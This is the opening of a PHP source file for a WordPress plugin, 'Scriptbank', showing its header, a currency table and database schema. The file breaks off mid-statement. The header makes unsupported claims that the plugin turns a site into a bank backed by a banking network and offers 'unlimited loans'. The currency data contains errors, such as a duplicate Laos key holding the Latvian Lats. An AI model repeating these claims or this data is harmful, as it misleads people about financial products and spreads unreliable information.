<?php
/**
 * Plugin Name: Scriptbank
 * Plugin URI: https://scriptbank.ct.ws/about
 * Description: This is a decentralized banking system that helps make your website a bank. You can process payment for your customers worldwide without needing an external payment processing systems, your customers will enjoy the  security of using Scriptbank for their online payments. You can also do more transactions like accepting secure deposits and investments from your customers. Plus your little banking network created from Scriptbank will be backed financially by the decentralized network of banks in the network. By using Scriptbank, your business will enjoy the same frequency of cash flows a bank enjoys.
 * Version: 0.0.1
 * Tags: point, credit, loyalty program, engagement, reward, woocommerce rewards, Cryptocurrency, decentralization, custom credit, custom stocks, investment, auto investment, real time dividends, buy and earn, profit sharing, loans, unlimited loans, unlimited investment, one click loan, marketing, marketing strategy, subscription, trading, crediting, credit trading, stock trading, exchange market, bond trading, forex trading, buddypress, woocommerce, mycred
 * Author: Scriptbank
 * Author URI: https://scriptbank.ct.ws/celebpastor
 * Author Email: admin@scriptbank.ct.ws
 * Requires at least: 4.8
 * Tested up to: 6.7
 * Text Domain: scriptbank
 * Domain Path: /lang
 * License: GPLv2 or later
 * License URI: http://www.gnu.org/licenses/gpl-2.0.html
 */

 require_once('inc/ap-plugin-scripteo/lib/SCRIPT_ADS_Model.php');
 
 if( ! class_exists( 'Scriptbank' ) ){
	class Scriptbank {
		//plugin version
		public $version = '0.0.1';
		
		private $default_note = array();

		private $model;

		private $isMycred = false;

		public $baseUrl		= "http://scriptbank.ct.ws/";
		
		// Instnace
		protected static $_instance = NULL;

		//currencies
		protected $currencies = [
			'ALL' => [
				'countryname' => 'Albania',
				'name' => 'Albanian lek',
				'symbol' => '&#76;&#101;&#107;'
			],

			'AFN' => [
				'countryname' => 'Afghanistan',
				'name' => 'Afghanistan Afghani',
				'symbol' => '&#1547;'
			],

			'ARS' => [
				'countryname' => 'Argentina',
				'name' => 'Argentine Peso',
				'symbol' => '&#36;'
			],

			'AWG' => [
				'countryname' => 'Aruba',
				'name' => 'Aruban Florin',
				'symbol' => '&#402;'
			],

			'AOA' => [
				'countryname' => 'Angola',
				'name' => 'Angolan kwanza',
				'symbol' => '&#75;&#122;'
			],

			'AED' => [
				'countryname' => 'United Arab Emirates',
				'name' => 'United Arab Emirates dirham',
				'symbol' => '&#1583;.&#1573;'
			],

			'AUD' => [
				'countryname' => 'Australia',
				'name' => 'Australian Dollar',
				'symbol' => '&#65;&#36;'
			],

			'AMD' => [
				'countryname' => 'Armenia',
				'name' => 'Armenian dram',
				'symbol' => '֏'
			],

			'AZN' => [
				'countryname' => 'Azerbaijan',
				'name' => 'Azerbaijani Manat',
				'symbol' => '&#8380;'
			],

			'BOB' => [
				'countryname' => 'Bolivia',
				'name' => 'Boliviano',
				'symbol' => '&#36;&#98;'
			],

			'BSD' => [
				'countryname' => 'The Bahamas',
				'name' => 'Bahamian Dollar',
				'symbol' => '&#66;&#36;'
			],

			'BBD' => [
				'countryname' => 'Barbados',
				'name' => 'Barbadian Dollar',
				'symbol' => '&#66;&#100;&#115;&#36;'
			],

			'BDT' => [
				'countryname' => 'People\'s Republic of Bangladesh',
				'name' => 'Bangladeshi Taka',
				'symbol' => '&#2547;'
			],

			'BIF' => [
				'countryname' => 'Burundi',
				'name' => 'Burundian franc',
				'symbol' => '&#70;&#66;&#117;',
				'zero-decimal' => true
			],

			'BYN' => [
				'countryname' => 'Belarus',
				'name' => 'Belarusian Ruble',
				'symbol' => '&#66;&#114;'
			],

			'BZD' => [
				'countryname' => 'Belize',
				'name' => 'Belize Dollar',
				'symbol' => '&#66;&#90;&#36;'
			],

			'BMD' => [
				'countryname' => 'British Overseas Territory of Bermuda',
				'name' => 'Bermudian Dollar',
				'symbol' => '&#66;&#68;&#36;'
			],

			'BAM' => [
				'countryname' => 'Bosnia and Herzegovina',
				'name' => 'Bosnia-Herzegovina Convertible Marka',
				'symbol' => '&#75;&#77;'
			],

			'BWP' => [
				'countryname' => 'Botswana',
				'name' => 'Botswanan Pula',
				'symbol' => '&#80;'
			],

			'BGN' => [
				'countryname' => 'Bulgaria',
				'name' => 'Bulgarian Lev',
				'symbol' => '&#1083;&#1074;'
			],

			'BRL' => [
				'countryname' => 'Brazil',
				'name' => 'Brazilian Real',
				'symbol' => '&#82;&#36;'
			],

			'BND' => [
				'countryname' => 'Sultanate of Brunei',
				'name' => 'Brunei Dollar',
				'symbol' => '&#66;&#36;'
			],

			'KHR' => [
				'countryname' => 'Cambodia',
				'name' => 'Cambodian Riel',
				'symbol' => '&#6107;'
			],

			'CAD' => [
				'countryname' => 'Canada',
				'name' => 'Canadian Dollar',
				'symbol' => '&#67;&#36;'
			],

			'CVE' => [
				'countryname' => 'Republic of Cape Verde',
				'name' => 'Cape Verdean escudo',
				'symbol' => '&#36;'
			],

			'KYD' => [
				'countryname' => 'Cayman Islands',
				'name' => 'Cayman Islands Dollar',
				'symbol' => '&#36;'
			],

			'KMF' => [
				'countryname' => 'Comoros',
				'name' => 'Comorian franc',
				'symbol' => '&#67;&#70;',
				'zero-decimal' => true
			],

			'KRW' => [
				'countryname' => 'South Korea',
				'name' => 'South Korean won',
				'symbol' => '&#8361;',
				'zero-decimal' => true
			],

			'CDF' => [
				'countryname' => 'Congo',
				'name' => 'Congolese franc',
				'symbol' => '&#70;&#67;'
			],

			'CLP' => [
				'countryname' => 'Chile',
				'name' => 'Chilean Peso',
				'symbol' => '&#36;',
				'zero-decimal' => true
			],

			'CNY' => [
				'countryname' => 'China',
				'name' => 'Chinese Yuan Renminbi',
				'symbol' => '&#165;'
			],

			'COP' => [
				'countryname' => 'Colombia',
				'name' => 'Colombian Peso',
				'symbol' => '&#36;'
			],

			'CRC' => [
				'countryname' => 'Costa Rica',
				'name' => 'Costa Rican Colón',
				'symbol' => '&#8353;'
			],

			'DJF' => [
				'countryname' => 'Djibouti',
				'name' => 'Djiboutian franc',
				'symbol' => '&#70;&#100;&#106;',
				'zero-decimal' => true
			],

			'DZD' => [
				'countryname' => 'Algeria',
				'name' => 'Algerian Dinar',
				'symbol' => '&#1583;&#1580;'
			],

			'CZK' => [
				'countryname' => 'Czech Republic',
				'name' => 'Czech Koruna',
				'symbol' => '&#75;&#269;'
			],

			'DKK' => [
				'countryname' => 'Denmark, Greenland, and the Faroe Islands',
				'name' => 'Danish Krone',
				'symbol' => '&#107;&#114;'
			],

			'DOP' => [
				'countryname' => 'Dominican Republic',
				'name' => 'Dominican Peso',
				'symbol' => '&#82;&#68;&#36;'
			],

			'XCD' => [
				'countryname' => 'Antigua and Barbuda, Commonwealth of Dominica, Grenada, Montserrat, St. Kitts and Nevis, Saint Lucia and St. Vincent and the Grenadines',
				'name' => 'Eastern Caribbean Dollar',
				'symbol' => '&#36;'
			],

			'ETB' => [
				'countryname' => 'Ethiopia',
				'name' => 'Ethiopian birr',
				'symbol' => '&#66;&#114;'
			],

			'EGP' => [
				'countryname' => 'Egypt',
				'name' => 'Egyptian Pound',
				'symbol' => '&#163;'
			],

			'EUR' => [
				'countryname' => 'European Union, Italy, Belgium, Bulgaria, Croatia, Cyprus, Czechia, Denmark, Estonia, Finland, France, Germany, 
								Greece, Hungary, Ireland, Latvia, Lithuania, Luxembourg, Malta, Netherlands, Poland, 
								Portugal, Romania, Slovakia, Slovenia, Spain, Sweden',
				'name' => 'Euro',
				'symbol' => '&#8364;'
			],

			'FKP' => [
				'countryname' => 'Falkland Islands',
				'name' => 'Falkland Islands (Malvinas) Pound',
				'symbol' => '&#70;&#75;&#163;'
			],

			'FJD' => [
				'countryname' => 'Fiji',
				'name' => 'Fijian Dollar',
				'symbol' => '&#70;&#74;&#36;'
			],

			'GIP' => [
				'countryname' => 'Gibraltar',
				'name' => 'Gibraltar Pound',
				'symbol' => '&#163;'
			],

			'GTQ' => [
				'countryname' => 'Guatemala',
				'name' => 'Guatemalan Quetzal',
				'symbol' => '&#81;'
			],

			'GYD' => [
				'countryname' => 'Guyana',
				'name' => 'Guyanese Dollar',
				'symbol' => '&#71;&#89;&#36;'
			],

			'HRK' => [
				'countryname' => 'Croatia',
				'name' => 'Croatian Kuna',
				'symbol' => '&#107;&#110;'
			],

			'HTG' => [
				'countryname' => 'Haiti',
				'name' => 'Haitian gourde',
				'symbol' => '&#71;'
			],

			'HNL' => [
				'countryname' => 'Honduras',
				'name' => 'Honduran Lempira',
				'symbol' => '&#76;'
			],

			'HKD' => [
				'countryname' => 'Hong Kong',
				'name' => 'Hong Kong Dollar',
				'symbol' => '&#72;&#75;&#36;'
			],

			'HUF' => [
				'countryname' => 'Hungary',
				'name' => 'Hungarian Forint',
				'symbol' => '&#70;&#116;'
			],

			'ISK' => [
				'countryname' => 'Iceland',
				'name' => 'Icelandic Króna',
				'symbol' => '&#237;&#107;&#114;'
			],

			'INR' => [
				'countryname' => 'India',
				'name' => 'Indian Rupee',
				'symbol' => '&#8377;'
			],

			'IDR' => [
				'countryname' => 'Indonesia',
				'name' => 'Indonesian Rupiah',
				'symbol' => '&#82;&#112;'
			],

			'ILS' => [
				'countryname' => 'Israel, Palestinian territories of the West Bank and the Gaza Strip',
				'name' => 'Israeli Shekel',
				'symbol' => '&#8362;'
			],

			'JMD' => [
				'countryname' => 'Jamaica',
				'name' => 'Jamaican Dollar',
				'symbol' => '&#74;&#36;'
			],

			'JPY' => [
				'countryname' => 'Japan',
				'name' => 'Japanese Yen',
				'symbol' => '&#165;',
				'zero-decimal' => true
			],

			'KZT' => [
				'countryname' => 'Kazakhstan',
				'name' => 'Kazakhstani Tenge',
				'symbol' => '&#8376;'
			],

			'KGS' => [
				'countryname' => 'Kyrgyz Republic',
				'name' => 'Kyrgyzstani Som',
				'symbol' => '&#1083;&#1074;'
			],

			'KES' => [
				'countryname' => 'Kenya',
				'name' => 'Kenyan shilling',
				'symbol' => '&#75;&#83;&#104;'
			],

			'LAK' => [
				'countryname' => 'Laos',
				'name' => 'Lao kip',
				'symbol' => '&#8365;'
			],

			'LAK' => [
				'countryname' => 'Laos',
				'name' => 'Latvian Lats',
				'symbol' => '&#8364;'
			],

			'LBP' => [
				'countryname' => 'Lebanon',
				'name' => 'Lebanese Pound',
				'symbol' => '&#76;&#163;'
			],

			'LRD' => [
				'countryname' => 'Liberia',
				'name' => 'Liberian Dollar',
				'symbol' => '&#76;&#68;&#36;'
			],

			'LSL' => [
				'countryname' => 'Kingdom of Lesotho',
				'name' => 'Lesotho loti',
				'symbol' => '&#76;'
			],

			'MAD' => [
				'countryname' => 'Morocco',
				'name' => 'Moroccan dirham',
				'symbol' => '&#1583;.&#1605;.'
			],

			'MDL' => [
				'countryname' => 'Moldova',
				'name' => 'Moldovan leu',
				'symbol' => '&#76;'
			],

			'MWK' => [
				'countryname' => 'Malawi',
				'name' => 'Malawian kwacha',
				'symbol' => '&#77;&#75;'
			],

			'MOP' => [
				'countryname' => 'Macao',
				'name' => 'Macanese pataca',
				'symbol' => '&#77;&#79;&#80;&#36;'
			],

			'MKD' => [
				'countryname' => 'North Macedonia',
				'name' => 'Macedonian Denar',
				'symbol' => '&#1076;&#1077;&#1085;'
			],

			'MYR' => [
				'countryname' => 'Malaysia',
				'name' => 'Malaysian Ringgit',
				'symbol' => '&#82;&#77;'
			],

			'MUR' => [
				'countryname' => 'Mauritius',
				'name' => 'Mauritian Rupee',
				'symbol' => '&#82;&#115;'
			],

			'MGA' => [
				'countryname' => 'Madagascar',
				'name' => 'Malagasy ariary',
				'symbol' => '&#65;&#114;',
				'zero-decimal' => true
			],

			'MRO' => [
				'countryname' => 'Mauritania',
				'name' => 'Mauritanian ouguiya',
				'symbol' => '&#85;&#77;'
			],

			'MXN' => [
				'countryname' => 'Mexico',
				'name' => 'Mexican Peso',
				'symbol' => '&#77;&#101;&#120;&#36;'
			],

			'MNT' => [
				'countryname' => 'Mongolia',
				'name' => 'Mongolian Tögrög',
				'symbol' => '&#8366;'
			],

			'MVR' => [
				'countryname' => 'The Maldives',
				'name' => 'Maldivian rufiyaa',
				'symbol' => '.&#1923;'
			],

			'MZN' => [
				'countryname' => 'Mozambique',
				'name' => 'Mozambican Metical',
				'symbol' => '&#77;&#84;'
			],

			'MMK' => [
				'countryname' => 'Myanmar (Burma)',
				'name' => 'Myanmar kyat',
				'symbol' => '&#75;'
			],

			'NAD' => [
				'countryname' => 'Namibia',
				'name' => 'Namibian Dollar',
				'symbol' => '&#78;&#36;'
			],

			'NPR' => [
				'countryname' => 'Federal Democratic Republic of Nepal',
				'name' => 'Nepalese Rupee',
				'symbol' => '&#82;&#115;&#46;'
			],

			'ANG' => [
				'countryname' => 'Curaçao and Sint Maarten',
				'name' => 'Netherlands Antillean Guilder',
				'symbol' => '&#402;'
			],

			'NZD' => [
				'countryname' => 'New Zealand, the Cook Islands, Niue, the Ross Dependency, Tokelau, the Pitcairn Islands',
				'name' => 'New Zealand Dollar',
				'symbol' => '&#36;'
			],

			'NIO' => [
				'countryname' => 'Nicaragua',
				'name' => 'Nicaraguan Córdoba',
				'symbol' => '&#67;&#36;'
			],

			'NGN' => [
				'countryname' => 'Nigeria',
				'name' => 'Nigerian Naira',
				'symbol' => '&#8358;'
			],

			'NOK' => [
				'countryname' => 'Norway and its dependent territories',
				'name' => 'Norwegian Krone',
				'symbol' => '&#107;&#114;'
			],

			'PAB' => [
				'countryname' => 'Panama',
				'name' => 'Panamanian Balboa',
				'symbol' => '&#66;&#47;&#46;'
			],

			'PGK' => [
				'countryname' => 'Papua New Guinea',
				'name' => 'Papua New Guinean kina',
				'symbol' => '&#75;'
			],

			'PKR' => [
				'countryname' => 'Pakistan',
				'name' => 'Pakistani Rupee',
				'symbol' => '&#82;&#115;'
			],

			'PYG' => [
				'countryname' => 'Paraguay',
				'name' => 'Paraguayan Guaraní',
				'symbol' => '&#8370;',
				'zero-decimal' => true
			],

			'PEN' => [
				'countryname' => 'Peru',
				'name' => 'Peruvian Sol',
				'symbol' => '&#83;&#47;&#46;'
			],

			'PHP' => [
				'countryname' => 'Philippines',
				'name' => 'Philippine Peso',
				'symbol' => '&#8369;'
			],

			'PLN' => [
				'countryname' => 'Poland',
				'name' => 'Polish Złoty',
				'symbol' => '&#122;&#322;'
			],

			'QAR' => [
				'countryname' => 'State of Qatar',
				'name' => 'Qatari Riyal',
				'symbol' => '&#65020;'
			],

			'RON' => [
				'countryname' => 'Romania',
				'name' => 'Romanian Leu (Leu Românesc)',
				'symbol' => '&#76;'
			],

			'RUB' => [
				'countryname' => 'Russian Federation, Abkhazia and South Ossetia, Donetsk and Luhansk',
				'name' => 'Russian Ruble',
				'symbol' => '&#8381;'
			],

			'RSD' => [
				'countryname' => 'Serbia',
				'name' => 'Serbian Dinar',
				'symbol' => '&#100;&#105;&#110;'
			],

			'RWF' => [
				'countryname' => 'Rwanda',
				'name' => 'Rwandan franc',
				'symbol' => '&#1585;.&#1587;',
				'zero-decimal' => true
			],

			'SHP' => [
				'countryname' => 'Saint Helena, Ascension and Tristan da Cunha',
				'name' => 'Saint Helena Pound',
				'symbol' => '&#163;'
			],

			'SAR' => [
				'countryname' => 'Saudi Arabia',
				'name' => 'Saudi Riyal',
				'symbol' => '&#65020;'
			],


			'SCR' => [
				'countryname' => 'Seychelles',
				'name' => 'Seychellois Rupee',
				'symbol' => '&#82;&#115;'
			],

			'SGD' => [
				'countryname' => 'Singapore',
				'name' => 'Singapore Dollar',
				'symbol' => '&#83;&#36;'
			],

			'SBD' => [
				'countryname' => 'Solomon Islands',
				'name' => 'Solomon Islands Dollar',
				'symbol' => '&#83;&#73;&#36;'
			],

			'SLL' => [
				'countryname' => 'Sierra Leone',
				'name' => 'Leone',
				'symbol' => '&#76;&#101;'
			],

			'SOS' => [
				'countryname' => 'Somalia',
				'name' => 'Somali Shilling',
				'symbol' => '&#83;&#104;&#46;&#83;&#111;'
			],


			'STD' => [
				'countryname' => 'São Tomé and Príncipe',
				'name' => 'Dobra',
				'symbol' => '&#68;&#98;'
			],

			'SZL' => [
				'countryname' => 'Eswatini',
				'name' => 'Swazi lilangeni',
				'symbol' => '&#76;'
			],

			'ZAR' => [
				'countryname' => 'South Africa',
				'name' => 'South African Rand',
				'symbol' => '&#82;'
			],

			'LKR' => [
				'countryname' => 'Sri Lanka',
				'name' => 'Sri Lankan Rupee',
				'symbol' => '&#82;&#115;'
			],

			'SVC' => [
				'countryname' => 'El Salvador',
				'name' => 'Salvadoran Colón',
				'symbol' => '&#36;'
			],

			'SEK' => [
				'countryname' => 'Sweden',
				'name' => 'Swedish Krona',
				'symbol' => '&#107;&#114;'
			],

			'CHF' => [
				'countryname' => 'Switzerland',
				'name' => 'Swiss Franc',
				'symbol' => '&#67;&#72;&#102;'
			],

			'SRD' => [
				'countryname' => 'Suriname',
				'name' => 'Suriname Dollar',
				'symbol' => '&#83;&#114;&#36;'
			],

			'TWD' => [
				'countryname' => 'Taiwan',
				'name' => 'New Taiwan Dollar',
				'symbol' => '&#78;&#84;&#36;'
			],

			'THB' => [
				'countryname' => 'Thailand',
				'name' => 'Thai Baht',
				'symbol' => '&#3647;'
			],

			'TJS' => [
				'countryname' => 'Tajikistan',
				'name' => 'Tajikistani somoni',
				'symbol' => 'sm'
			],

			'TTD' => [
				'countryname' => 'Trinidad and Tobago',
				'name' => 'Trinidad and Tobago Dollar',
				'symbol' => '&#84;&#84;&#36;'
			],

			'TOP' => [
				'countryname' => 'Tonga',
				'name' => 'Pa\'anga',
				'symbol' => '&#84;&#36;'
			],

			'TRY' => [
				'countryname' => 'Turkey, Turkish Republic of Northern Cyprus',
				'name' => 'Turkey Lira',
				'symbol' => '&#8378;'
			],

			'TZS' => [
				'countryname' => 'Tanzania',
				'name' => 'Tanzanian shilling',
				'symbol' => 'TSh'
			],

			'UAH' => [
				'countryname' => 'Ukraine',
				'name' => 'Ukrainian Hryvnia',
				'symbol' => '&#8372;'
			],

			'GBP' => [
				'countryname' => 'United Kingdom, Jersey, Guernsey, the Isle of Man, Gibraltar, South Georgia and the South Sandwich Islands, the British Antarctic Territory, and Tristan da Cunha',
				'name' => 'United Kingdom Pound Sterling',
				'symbol' => '&#163;'
			],

			'GEL' => [
				'countryname' => 'Georgia',
				'name' => 'Georgian lari',
				'symbol' => '&#4314;'
			],

			'GMD' => [
				'countryname' => 'Gambia',
				'name' => 'Gambian dalasi',
				'symbol' => '&#68;'
			],

			'GNF' => [
				'countryname' => 'Guinea',
				'name' => 'Guinean franc',
				'symbol' => '&#70;&#71;',
				'zero-decimal' => true
			],

			'UGX' => [
				'countryname' => 'Uganda',
				'name' => 'Ugandan Shilling',
				'symbol' => '&#85;&#83;&#104;',
				'zero-decimal' => true
			],

			'USD' => [
				'countryname' => 'United States',
				'name' => 'United States Dollar',
				'symbol' => '&#36;'
			],

			'UYU' => [
				'countryname' => 'Uruguayan',
				'name' => 'Peso Uruguayolar',
				'symbol' => '&#36;&#85;'
			],

			'UZS' => [
				'countryname' => 'Uzbekistan',
				'name' => 'Uzbekistani Som',
				'symbol' => '&#1083;&#1074;'
			],

			'VND' => [
				'countryname' => 'Vietnam',
				'name' => 'Vietnamese Dong',
				'symbol' => '&#8363;',
				'zero-decimal' => true
			],

			'VUV' => [
				'countryname' => 'Vanuatu',
				'name' => 'Vanuatu vatu',
				'symbol' => '&#86;&#84;',
				'zero-decimal' => true
			],

			'WST' => [
				'countryname' => 'Samoa',
				'name' => 'Samoan tālā',
				'symbol' => '&#87;&#83;&#36;'
			],

			'XAF' => [
				'countryname' => 'Cameroon, Central African Republic, Chad, Republic of the Congo, Equatorial Guinea and Gabon',
				'name' => 'Central African CFA franc',
				'symbol' => '&#70;&#67;&#70;&#65;',
				'zero-decimal' => true
			],

			'XOF' => [
				'countryname' => 'Benin, Burkina Faso, Guinea-Bissau, Ivory Coast, Mali, Niger, Senegal and Togo.',
				'name' => 'West African CFA franc',
				'symbol' => 'CFA',
				'zero-decimal' => true
			],

			'XPF' => [
				'countryname' => 'French Polynesia, New Caledonia, and Wallis and Futuna.',
				'name' => 'CFP franc',
				'symbol' => '&#70;',
				'zero-decimal' => true
			],

			'YER' => [
				'countryname' => 'Yemen',
				'name' => 'Yemeni Rial',
				'symbol' => '&#65020;'
			],

			'ZMW' => [
				'countryname' => 'Zambia',
				'name' => 'Zambian kwacha',
				'symbol' => 'ZK'
			]
		];
		
		//whether or not we are registering a Business Manager note
		public static $isBusinessManagerNote = false;
		
		//whether or not the current user is a business manager
		public static $isBusinessManager = false;

		//the default referer of this script to another user.
		public $referer;
		
		public static function instance(){
			if( is_null( self::$_instance ) ){
				self::$_instance = new self();
			}
			return self::$_instance;
		}
		
		/**
		 * Not allowed
		 * @since 0.1
		 * @version 0.1
		 */
		public function __clone() { _doing_it_wrong( __FUNCTION__, 'Cheatin&#8217; huh?', '0.0.1' ); }

		/**
		 * Not allowed
		 * @since 0.1
		 * @version 0.1
		 */
		public function __wakeup() { _doing_it_wrong( __FUNCTION__, 'Cheatin&#8217; huh?', '0.0.1' ); }
		
		public function __construct(){
			
			$this->isMycred 	= function_exists('mycred');
			if( ! $this->isMycred ) {
				add_action( 'admin_notices', array( $this, 'scriptbank_notices__mycred_error' ) );
				
			} else {			
				add_action( 'admin_notices', array( $this, 'scriptbank_notices__mycred_success' ) );
			}

			$serverCred = get_site_option('site_credit_abbr');

			if( ! $serverCred ){
				add_action('admin_notices', array($this, 'scriptbank_registeration__notices'));
			}
			
			$defaults = array(
					'walletID' 	=> '',//this is the unique wallet ID of the user, this data is used to cryptographically link all the account of a particular user to a wallet. So that it can be recognized everywhere it is found.
					'noteID'		=> '0000',//this a unique nonce of the note, it increase everytime there is a transaction using this note
					'noteAddress'	=> '', //this is the public key of the note, it is used to encrypt data that should be read by this note alone.
					'noteSecret'	=> '', //this is the private key of the note, used by the note owner to recieve funds sent to this note address. If you think your note Secret is compromized, you can recreate it and change your note address. To aviod it not affecting business, you can use the connectedNote parameter to link your new note to the compromized note and maintain the security on your note.
					'noteKey'		=> '', //this is the increment value of the nonce above, this means the noteKey divided by the current note ID should give us the total transaction done by this note.
					'noteValue' 	=> 0, //this is the value of the note. 
					'noteType'	=> 'SBCRD',//this is the unique code of the note you are using, anything that changes this note type would change the transactional value of the note to the new note type.
					'transValue'	=> 0, //this is the last transaction value of the note. 
					'transTime' 	=> 0, //this is the last time stamp of the transaction on the note.
					'transType'	 	=> 'CREATE',//this is the type of transaction conducted by the note.
					'transHash'		=> '',//this is half of the hash of the last transaction block this note created. To create a new transaction block, then this note must verify this hash.
					'transKey'		=> '', //this is the private key of the last bock produced by this note.
					'profitKeys'	=> [],//this is the private key of the product block held by the note for profit sharing.
					'noteServer'	=> "https://".$_SERVER['HTTP_HOST'], //the server where the note is hosted. The note will be found of sending request to this server to connect to the network.
					'noteHash'		=> '',//this is the last hash value of the note
					'noteSign'		=> '', //this is the signature built using the noteHash and the secret of the note.
					'noteSubs'		=> [], //this is an array of the total subsription on this note
					'noteBudgets'	=> [], //this is an array of the total budget on this note.
					'agreements' 	=> [], //this is an array of private keys of agreements held by this note.
					'blockKey'		=> '',//this is the private key to the note's current block. Used to verify that the note actually signed the block it created.
					'blockHash'		=> '',//this is the hash of the total hash of the transaction block concerned. This is required to verify if the note created the transaction block it is processing wiith.
					'BMKey'			=> '', //this is the note address of the business manager that controls this note network.
					);
					
			$this->default_note = $defaults;
			//first we create theScriptbill database tables we will use to query Scriptbank Transactional data.
			$this->createTables();
			//$this->require();
			$this->define();
			$this->actions();
			$this->filters();
			//$this->runSocketServer();
			require_once plugin_dir_path(__FILE__) . 'inc/ap-plugin-scripteo/bsa-pro.php';
			$this->model 		= new BuySellAdsPro();
			add_action("init", array( $this, "add_advert_model"));
			//register_activation_hook( __FILE__, $this->add_pages() );
			/*register_activation_hook(__FILE__, $this->model->onActivate());
			register_uninstall_hook(__FILE__, $this->model->onUninstall());*/
		}

		public function add_advert_model(){
			$model 	= new SCRIPT_ADS_Model();
			$spaces = $model->getSpaces();
			$activate = get_site_option('scriptbill_calendar');

			if( ! $activate){
				$this->model->onActivate();
				set_site_option("scriptbill_calendar", "true");
			}
				

			if( ! $spaces || count($spaces) < 3 ){
				//add the spaces
				$spaces = array(
					'Script Senior',
					'Script Cheif',
					'Script Major'
				);

				$this->spaces = $spaces;

				foreach($spaces as $index => $space ){
					$template = "default";

					if(! $index){
						$template = 'facebook-1';
					}elseif($index == 1 ){
						$template = 'facebook-2';
					} else {
						$template = 'modern-1';
					}
					$model->addNewSpace(null, 
					$space, 
					$space . ' Section',
					'Create Scriptbank Advert', 50, 50, 50,
					25, 250, 2500, 1000, 10000, 1000000, 5, 50, 500,
					5, 10, 'bsaGridGutter', $template, 'default', '0', 1, 1, '', '',
					'', '', '', '', '', '', '', '', '', '', 'none', 'scriptAds', 'none',
					'', '', '', '', 0, '', '', 0, '', 'active',  NULL, NULL);
				}
			}
		}
		
		private function createTables(){
			global $wpdb;
			$charset_collate = $wpdb->get_charset_collate();
			$query = "
			CREATE TABLE IF NOT EXISTS {$wpdb->prefix}scriptTransactions (
				insertID INT(10) NOT NULL AUTO_INCREMENT,
				blockID VARCHAR(255) NOT NULL,
				formerBlockID VARCHAR(255) DEFAULT '' NOT NULL,
				nextBlockID VARCHAR(255) NOT NULL,
				noteHash VARCHAR(255) NOT NULL,
				realHash VARCHAR(255) NOT NULL,
				blockHash VARCHAR(255) NOT NULL,
				creditType VARCHAR(255) DEFAULT 'scriptbank' NOT NULL,
				budgetRefs VARCHAR(255),
				transHash	VARCHAR(255) NOT NULL,
				totalHASH VARCHAR(255) NOT NULL,
				noteServer VARCHAR(255) NOT NULL,
				noteValue FLOAT(25, 12) NOT NULL,
				noteType VARCHAR(255) NOT NULL,
				noteSign VARCHAR(255) NOT NULL,
				transValue FLOAT(25, 12) NOT NULL,
				transType VARCHAR(255) NOT NULL,
				transTime BIGINT(255) NOT NULL,
				recipient VARCHAR(255) DEFAULT '' NOT NULL,
				walletHASH VARCHAR(255) DEFAULT '' NOT NULL,
				formerWalletHASH VARCHAR(255) DEFAULT '' NOT NULL,
				nextWalletHASH VARCHAR(255) DEFAULT '' NOT NULL,
				walletSign VARCHAR(255) NOT NULL,
				blockKey VARCHAR(255) NOT NULL,
				blockSign VARCHAR(255) NOT NULL,
				blockRef VARCHAR(255),
				signRef VARCHAR(255),
				expiry	BIGINT(255) NOT NULL,
				exchangeNote VARCHAR(255) NOT NULL,
				agreements VARCHAR(255) DEFAULT '{}' NOT NULL,
				agreeHash VARCHAR(255),
				lastAgreeHash VARCHAR(255),
				noteID VARCHAR(255) NOT NULL,
				time datetime DEFAULT '0000-00-00 00:00:00' NOT NULL,
				interestType  VARCHAR(30) DEFAULT 'PT' NOT NULL,
				interestRate  INT(10) DEFAULT '0.2' NOT NULL,
				exBlockID VARCHAR(255),
				exNextBlockID VARCHAR(255),
				exFormerBlockID VARCHAR(255),
				referenceID VARCHAR(255),
				referenceKey VARCHAR(255),
				splitID 	VARCHAR(255),
				productBlockID	VARCHAR(255),
				productNextBlockID	VARCHAR(255),
				productFormerBlockID	VARCHAR(255),
				lastBlockHash	VARCHAR(255),
				lastNoteHash	VARCHAR(255),
				productID	VARCHAR(255),
				budgetID	VARCHAR(255),
				budgetCredit	VARCHAR(255),
				rankCode	VARCHAR(255),
				witnesses	VARCHAR(255),
				confirmed	VARCHAR(255),
				agreement	VARCHAR(255),
				IP			VARCHAR(255),
				PORT	INT(25),
				data VARCHAR(255),
				PRIMARY KEY (insertID)
				){$charset_collate};
";
				//table that carries the exchange note information for the network.
				$query2 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}scriptExchanges (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					exchangeID VARCHAR(255) NOT NULL,
					noteValue FLOAT(25, 12) NOT NULL,
					demandValue FLOAT( 25, 12 ) DEFAULT '0.0000000000' NOT NULL,
					exchangeValue FLOAT( 25, 12 ) DEFAULT '0.0000000000' NOT NULL,
					demandCredit VARCHAR(255) NOT NULL,
					walletID VARCHAR(255) NOT NULL,
					exchangeKey  VARCHAR(255) NOT NULL,
					blockID   VARCHAR(255) NOT NULL,
					transType VARCHAR(50) NOT NULL,
					transValue FLOAT(25, 12) NOT NULL,
					blockKey	VARCHAR(255) NOT NULL,
					budgetID  VARCHAR(255) NOT NULL,
					noteID	VARCHAR(255) NOT NULL,
					noteKey VARCHAR(255) NOT NULL,
					transKey VARCHAR(255) NOT NULL,
					transTime BIGINT(255) NOT NULL,
					noteServer VARCHAR(255) NOT NULL,
					noteHash   VARCHAR(255) NOT NULL,
					transHash  VARCHAR(255) NOT NULL,
					blockHash  VARCHAR(255) NOT NULL,
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
				$query3 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}scriptAgreements (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					agreeID VARCHAR(255) NOT NULL,
					agreeSign VARCHAR(255) NOT NULL,
					agreeKey VARCHAR(255) NOT NULL,
					senderSign VARCHAR(255) NOT NULL,
					senderID  VARCHAR(255) NOT NULL,
					senderKey   VARCHAR(255) NOT NULL,
					recieverID VARCHAR(50) NOT NULL,
					recieverSign	VARCHAR(255) NOT NULL,
					recieverKey VARCHAR(255) NOT NULL,
					maxExecTime  BIGINT(255) NOT NULL,
					agreeType	VARCHAR(255) DEFAULT 'normal' NOT NULL,
					ExecTime BIGINT(255) NOT NULL,
					value   FLOAT(25, 12) DEFAULT '0.000000000' NOT NULL,
					isPeriodic VARCHAR(25) DEFAULT 'FALSE' NOT NULL,
					times 		INT(25) DEFAULT '0' NOT NULL,
					payTime   INT(25) DEFAULT '0' NOT NULL,
					payPeriod  VARCHAR(25) DEFAULT '1 week' NOT NULL,
					delayInterest  INT(25) DEFAULT '0' NOT NULL,
					interestType   VARCHAR(25) DEFAULT 'SIMPLE' NOT NULL,
